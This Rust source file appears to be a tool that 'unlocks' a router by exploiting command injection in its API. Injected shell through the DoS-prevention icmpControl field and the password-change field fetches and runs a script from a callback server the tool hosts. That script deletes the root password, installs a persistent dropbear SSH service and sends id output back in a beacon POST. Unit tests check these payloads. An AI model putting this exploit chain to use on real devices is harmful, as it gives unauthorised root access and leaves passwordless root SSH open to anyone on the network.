use super::connection::{code_of, ok, str_of, LineSink, RouterClient, RouterError};
use crate::ssh::{port_open, ssh_port_open};
use serde_json::{json, Value};
use std::net::UdpSocket;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};
use tokio::io::{AsyncReadExt, AsyncWriteExt};

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DosSettings {
    pub raw: Value,
}

impl RouterClient {
    pub async fn get_dos_preventions(&mut self) -> Result<Value, RouterError> {
        self.call("getDosPreventions", None).await
    }

    pub async fn set_dos_preventions(&mut self, params: Value) -> Result<Value, RouterError> {
        self.call("setDosPreventions", Some(params)).await
    }

    pub async fn get_users(&mut self) -> Result<Value, RouterError> {
        self.call("getUsers", None).await
    }

    pub async fn change_user_password(
        &mut self,
        record_id: &str,
        password: &str,
    ) -> Result<Value, RouterError> {
        self.call(
            "changeUserPassword",
            Some(json!({
                "recordId": record_id,
                "password": password,
                "changePassword": "1",
                "userType": "2",
            })),
        )
        .await
    }
}

pub fn build_restore(before: Option<&Value>) -> Value {
    let mut restore = serde_json::Map::new();
    if let Some(b) = before {
        let flags = [
            ("synPacketStatus", "synPackets", "128"),
            ("udpConnectionStatus", "udpConnection", "64"),
            ("icmpPingStatus", "icmpPing", "20"),
            ("icmpControlStatus", "icmpControl", "20"),
        ];
        for (status_key, value_key, default) in flags {
            let v = str_of(b, status_key);
            if v == "1" || v == "true" {
                restore.insert(status_key.to_string(), Value::String("1".into()));
                let val = str_of(b, value_key);
                restore.insert(
                    value_key.to_string(),
                    Value::String(if val.is_empty() { default.to_string() } else { val }),
                );
            }
        }
    }
    Value::Object(restore)
}

pub fn installer_script(callback: &str) -> String {
    let script = r#"#!/bin/sh
passwd -d root
cat > /etc/init.d/idu-ssh <<'INIT'
#!/bin/sh /etc/rc.common
START=99
STOP=01
start() { passwd -d root; dropbear -B -R -p 0.0.0.0:22 >/dev/null 2>&1 || dropbear -R -p 0.0.0.0:22 >/dev/null 2>&1; return 0; }
stop()  { killall dropbear >/dev/null 2>&1; return 0; }
reload() { start; }
INIT
chmod +x /etc/init.d/idu-ssh
ln -sf ../init.d/idu-ssh /etc/rc.d/S99idu-ssh
ln -sf ../init.d/idu-ssh /etc/rc.d/K01idu-ssh
dropbear -B -R -p 0.0.0.0:22 >/dev/null 2>&1 || dropbear -R -p 0.0.0.0:22 >/dev/null 2>&1
{ echo "id: $(id)"; echo "sshd: $(netstat -lnt 2>/dev/null | grep -c ':22')"; } | curl -s -X POST --data-binary @- http://__CB__/beacon 2>&1
echo installed
"#;
    script.replace("__CB__", callback)
}

pub fn salt() -> String {
    const LETTERS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    (0..3)
        .map(|_| LETTERS[(rand::random::<u32>() as usize) % LETTERS.len()] as char)
        .collect()
}

pub fn payload_password_clear() -> String {
    format!("{}$(passwd${{IFS}}-d${{IFS}}root)", salt())
}

pub fn payload_start_dropbear() -> String {
    format!("{}$(dropbear${{IFS}}-p${{IFS}}22)", salt())
}

pub fn user_records(users: &Value) -> Vec<Value> {
    let results = users.get("results");
    let list = results
        .and_then(|r| r.get("results").or(Some(r)))
        .unwrap_or(&Value::Null);
    list.as_array().cloned().unwrap_or_default()
}

pub fn local_ip_for(host: &str) -> Result<String, String> {
    let sock = UdpSocket::bind("0.0.0.0:0").map_err(|e| e.to_string())?;

    sock.connect((host, 80)).map_err(|e| e.to_string())?;
    let addr = sock.local_addr().map_err(|e| e.to_string())?;
    Ok(addr.ip().to_string())
}

#[derive(Default)]
struct CallbackState {
    fetched: bool,
    beacon: Option<String>,
}

struct CallbackServer {
    handle: tokio::task::JoinHandle<()>,
}

impl CallbackServer {
    async fn start(script: String, sink: LineSink, state: Arc<Mutex<CallbackState>>) -> Result<Self, String> {
        let listener = tokio::net::TcpListener::bind(("0.0.0.0", 8080))
            .await
            .map_err(|e| format!("callback bind :8080 failed: {e}"))?;
        let handle = tokio::spawn(async move {
            loop {
                let (mut stream, peer) = match listener.accept().await {
                    Ok(pair) => pair,
                    Err(_) => break,
                };
                let script = script.clone();
                let sink = sink.clone();
                let state = state.clone();
                tokio::spawn(async move {
                    let _ = handle_callback(&mut stream, peer.ip().to_string(), &script, &sink, &state).await;
                });
            }
        });
        Ok(Self { handle })
    }
}

impl Drop for CallbackServer {
    fn drop(&mut self) {
        self.handle.abort();
    }
}

async fn handle_callback(
    stream: &mut tokio::net::TcpStream,
    peer: String,
    script: &str,
    sink: &LineSink,
    state: &Arc<Mutex<CallbackState>>,
) -> std::io::Result<()> {
    let mut head = Vec::new();
    let mut buf = [0u8; 1024];
    let header_end;
    loop {
        let n = stream.read(&mut buf).await?;
        if n == 0 {
            return Ok(());
        }
        head.extend_from_slice(&buf[..n]);
        if let Some(pos) = find_header_end(&head) {
            header_end = pos;
            break;
        }
        if head.len() > 16_000 {
            return Ok(());
        }
    }
    let headers = String::from_utf8_lossy(&head[..header_end]).to_string();
    let first = headers.lines().next().unwrap_or("").to_string();
    let content_length = headers
        .lines()
        .skip(1)
        .find_map(|l| {
            let lower = l.to_ascii_lowercase();
            lower
                .strip_prefix("content-length:")
                .and_then(|v| v.trim().parse::<usize>().ok())
        })
        .unwrap_or(0);
    let mut body = head[header_end + 4..].to_vec();
    while body.len() < content_length {
        let n = stream.read(&mut buf).await?;
        if n == 0 {
            break;
        }
        body.extend_from_slice(&buf[..n]);
    }
    body.truncate(content_length);
    if first.starts_with("GET") {
        if let Ok(mut st) = state.lock() {
            st.fetched = true;
        }
        (sink)(&format!("  [callback] installer fetched by {peer}"));
        let payload = script.as_bytes();
        let header = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            payload.len()
        );
        stream.write_all(header.as_bytes()).await?;
        stream.write_all(payload).await?;
    } else if first.starts_with("POST") {
        let beacon = String::from_utf8_lossy(&body).to_string();
        if let Ok(mut st) = state.lock() {
            st.beacon = Some(beacon.clone());
        }
        (sink)(&format!(
            "  [beacon] {}",
            beacon.replace('\n', " | ").trim()
        ));
        stream
            .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
            .await?;
    }
    stream.flush().await
}

fn find_header_end(buf: &[u8]) -> Option<usize> {
    buf.windows(4).position(|w| w == b"\r\n\r\n")
}

async fn wait_for_ssh(host: &str, seconds: u64) -> bool {
    let deadline = Instant::now() + Duration::from_secs(seconds);
    loop {
        if ssh_port_open(host).await {
            return true;
        }
        if Instant::now() >= deadline {
            return false;
        }
        tokio::time::sleep(Duration::from_secs(1)).await;
    }
}

pub async fn unlock(base: &str, password: &str, sink: LineSink) -> Result<bool, RouterError> {
    let mut client = RouterClient::new(base, password, sink.clone())?;
    let host = client.host.clone();

    let ip = match local_ip_for(&host) {
        Ok(ip) => ip,
        Err(e) => {
            (sink)(&format!("[!!] {e}"));
            return Ok(false);
        }
    };
    (sink)(&format!("[01] local address {ip}"));
    let cb = format!("{ip}:8080");
    let state = Arc::new(Mutex::new(CallbackState::default()));
    let server = match CallbackServer::start(installer_script(&cb), sink.clone(), state.clone()).await {
        Ok(s) => s,
        Err(e) => {
            (sink)(&format!("[!!] {e}"));
            return Ok(false);
        }
    };
    (sink)(&format!("[02] callback listening on http://{cb}/"));

    let result = unlock_inner(&mut client, &cb, &host, &sink).await;
    drop(server);
    match result {
        Ok(v) => Ok(v),
        Err(e) => {
            (sink)(&format!("[!!] {e}"));
            Ok(false)
        }
    }
}

async fn unlock_inner(
    client: &mut RouterClient,
    cb: &str,
    host: &str,
    sink: &LineSink,
) -> Result<bool, RouterError> {
    client.connect().await?;

    (sink)("[03] probing getDosPreventions");
    let dos = client.get_dos_preventions().await?;
    let before = dos.get("results").cloned();
    let payload = format!("1 -j RETURN; curl -s http://{cb}>/a; sh /a ; #");
    let restore = build_restore(before.as_ref());

    let mut refused_code: Option<String> = None;
    match client
        .set_dos_preventions(json!({"icmpControlStatus": "1", "icmpControl": payload}))
        .await
    {
        Ok(hit) => {
            if !ok(&hit) {
                (sink)(&format!("[04] icmpControl refused: {}", code_of(&hit)));
                refused_code = Some(code_of(&hit));
            } else {
                (sink)(&format!(
                    "[04] icmpControl payload sent ({} chars)",
                    payload.chars().count()
                ));
            }
        }
        Err(e) => {

            (sink)(&format!("[04] icmpControl request error: {e}"));
        }
    }
    let _ = refused_code;
    match client.set_dos_preventions(restore).await {
        Ok(put_back) if ok(&put_back) => (sink)("[05] DoS settings restored"),
        Ok(put_back) => (sink)(&format!("[05] WARN restore failed {}", code_of(&put_back))),
        Err(e) => (sink)(&format!("[05] WARN restore error {e}")),
    }

    (sink)(&format!("[06] waiting for dropbear on {host}:22"));
    if wait_for_ssh(host, 25).await {
        (sink)("[07] SSH ONLINE");
        return Ok(true);
    }

    (sink)("[08] trying changeUserPassword direct bootstrap");
    let users = match client.get_users().await {
        Ok(u) => u,
        Err(RouterError::Protocol(msg)) => {
            (sink)(&format!(
                "[08] router returned invalid HTTP status ({msg}), checking SSH directly"
            ));
            if wait_for_ssh(host, 10).await {
                (sink)("[09] SSH ONLINE");
                return Ok(true);
            }
            return Ok(false);
        }
        Err(e) => return Err(e),
    };

    for rec in user_records(&users) {
        if str_of(&rec, "userType") != "2" {
            continue;
        }
        let rid = str_of(&rec, "recordId");
        let p1 = payload_password_clear();
        match client.change_user_password(&rid, &p1).await {
            Ok(r1) => (sink)(&format!(
                "[09] payload 1 :: {} ({} chars)",
                ok(&r1),
                p1.chars().count()
            )),
            Err(e) => (sink)(&format!("[09] payload 1 error: {e}")),
        }
        tokio::time::sleep(Duration::from_millis(1500)).await;
        let p2 = payload_start_dropbear();
        match client.change_user_password(&rid, &p2).await {
            Ok(r2) => (sink)(&format!(
                "[10] payload 2 :: {} ({} chars)",
                ok(&r2),
                p2.chars().count()
            )),
            Err(e) => (sink)(&format!("[10] payload 2 error: {e}")),
        }
    }

    if wait_for_ssh(host, 20).await {
        (sink)("[11] SSH ONLINE via password route");
        return Ok(true);
    }
    (sink)("[!!] no SSH listener after both routes");
    Ok(false)
}

pub async fn rig_port_open(host: &str, port: u16) -> bool {
    port_open(host, port, Duration::from_millis(1200)).await
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn restore_preserves_enabled_dos_flags_only() {
        let before = json!({
            "synPacketStatus": true, "synPackets": "256",
            "udpConnectionStatus": "1", "udpConnection": "64",
            "icmpPingStatus": "0", "icmpPing": "20",
            "icmpControlStatus": "1", "icmpControl": "20"
        });
        let restore = build_restore(Some(&before));
        assert_eq!(restore["synPacketStatus"], "1");
        assert_eq!(restore["synPackets"], "256");
        assert_eq!(restore["udpConnectionStatus"], "1");
        assert_eq!(restore["icmpPingStatus"], Value::Null);
        assert_eq!(restore["icmpControlStatus"], "1");
        assert_eq!(restore["icmpControl"], "20");
        assert_eq!(build_restore(None), json!({}));
    }

    #[test]
    fn installer_embeds_callback_and_persistence() {
        let s = installer_script("192.168.31.131:8080");
        assert!(s.contains("http://192.168.31.131:8080/beacon"));
        assert!(s.contains("/etc/init.d/idu-ssh"));
        assert!(s.contains("START=99"));
        assert!(s.contains("passwd -d root"));
        assert!(s.contains("curl -s -X POST --data-binary @-"));
        assert!(!s.contains("__CB__"));
    }

    #[test]
    fn password_payloads_fit_under_32_chars() {
        for _ in 0..50 {
            let p1 = payload_password_clear();
            let p2 = payload_start_dropbear();
            assert!(p1.len() <= 32, "{}", p1);
            assert!(p2.len() <= 32, "{}", p2);
            assert_eq!(p1.len(), 30);
            assert_eq!(p2.len(), 30);
            assert!(p1.as_bytes()[3] == b'$');
            assert!(!p1.contains(' '));
        }
    }

    #[test]
    fn user_records_handles_both_shapes() {
        let a = json!({"results": {"results": [{"userType": "2", "recordId": "cfg1"}, {"userType": "1"}]}});
        let recs = user_records(&a);
        assert_eq!(recs.len(), 2);
        assert_eq!(str_of(&recs[0], "recordId"), "cfg1");

        let b = json!({"results": [{"userType": "2", "recordId": "cfg2"}]});
        let recs = user_records(&b);
        assert_eq!(recs.len(), 1);
        assert_eq!(str_of(&recs[0], "recordId"), "cfg2");

        assert!(user_records(&json!({"results": null})).is_empty());
    }
}
